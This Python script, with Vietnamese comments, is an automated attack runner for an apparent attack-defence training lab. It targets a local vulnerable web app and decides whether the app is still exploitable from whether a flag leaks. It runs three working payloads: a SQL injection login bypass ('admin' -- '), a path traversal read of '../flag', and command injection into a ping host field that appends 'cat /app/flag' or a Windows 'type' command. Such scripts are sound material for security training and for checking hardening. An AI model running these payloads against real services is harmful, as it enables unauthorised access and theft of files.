#!/usr/bin/env python3
"""Kich ban tan cong tu dong vao AD-Lab (chi dung trong lab cua ban).

Chay duoc tren Windows/Linux/Docker (chi dung thu vien chuan).

Vi du:
    python scripts/attack.py
    python scripts/attack.py http://127.0.0.1:5001
    TARGET=http://vuln-hardened:5000 python3 /lab/attack.py

Exit code: 0 = service bi khai thac (lay duoc flag), 1 = khong lay duoc flag.
"""
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

DEFAULT_TARGET = "http://127.0.0.1:5000"
DEFAULT_LINUX_FLAG_PATH = "/app/flag"  # duong dan flag BEN TRONG container vuln
ROOT = Path(__file__).resolve().parent.parent
FLAG_RE = re.compile(r"FLAG\{[^}]*\}")

for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


def _http(target, method, path, data=None, timeout=8.0):
    url = target + path
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:
        return 0, str(exc)


def run_attack(target=None, flag_path=None, linux_flag_path=None):
    """Chay 3 don tan cong, in ket qua, tra ve True neu lay duoc flag."""
    target = (target or os.environ.get("TARGET") or DEFAULT_TARGET).rstrip("/")
    flag_path = (
        flag_path
        or os.environ.get("ADLAB_FLAG_PATH")
        or str(ROOT / "vuln-app" / "flag")
    )
    linux_flag_path = linux_flag_path or os.environ.get("ADLAB_LINUX_FLAG_PATH") or DEFAULT_LINUX_FLAG_PATH
    leaked = []

    print("=" * 50)
    print(f"[*] Attack target: {target}")
    print("=" * 50)

    # [1] SQL injection - bypass login
    print("\n[1] SQL injection - login bypass (/login)")
    status, body = _http(
        target, "POST", "/login", {"username": "admin' -- ", "password": "wrong"}
    )
    if "Welcome admin" in body:
        print("[+] VULN: bypassed login as admin (auth bypass)")
    else:
        print(f"[-] Login bypass failed/blocked (status={status})")

    # [2] Path traversal - doc flag (tu notes/ len mot cap -> vuln-app/flag = /app/flag)
    print("\n[2] Path traversal - doc flag qua /download")
    status, body = _http(
        target, "GET", "/download?" + urllib.parse.urlencode({"file": "../flag"})
    )
    match = FLAG_RE.search(body)
    if match:
        print(f"[+] VULN: leaked flag via path traversal: {match.group(0)}")
        leaked.append(match.group(0))
    else:
        print(f"[-] Path traversal failed/blocked (status={status}, no flag in response)")

    # [3] Command injection
    print("\n[3] Command injection - /ping?host=...")
    if os.name == "nt":
        # Windows local: cmd.exe -> "& type <duong dan flag>"
        payload = f'127.0.0.1 & type "{flag_path}"'
    else:
        # Linux/Docker: sh -> "; cat /app/flag"
        payload = f"127.0.0.1; cat {linux_flag_path}"
    print(f"    payload: {payload}")
    status, body = _http(
        target, "GET", "/ping?" + urllib.parse.urlencode({"host": payload})
    )
    match = FLAG_RE.search(body)
    if match:
        print(f"[+] VULN: leaked flag via command injection: {match.group(0)}")
        leaked.append(match.group(0))
    else:
        print(f"[-] Command injection failed/blocked (status={status}, no flag in response)")

    print()
    if leaked:
        print(f"==> RESULT: service is VULNERABLE ({len(leaked)} flag leak path(s))")
        return True
    print("==> RESULT: no flag leaked (service looks protected)")
    return False


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else None
    flag_path = sys.argv[2] if len(sys.argv) > 2 else None
    vulnerable = run_attack(target, flag_path)
    sys.exit(0 if vulnerable else 1)


if __name__ == "__main__":
    main()
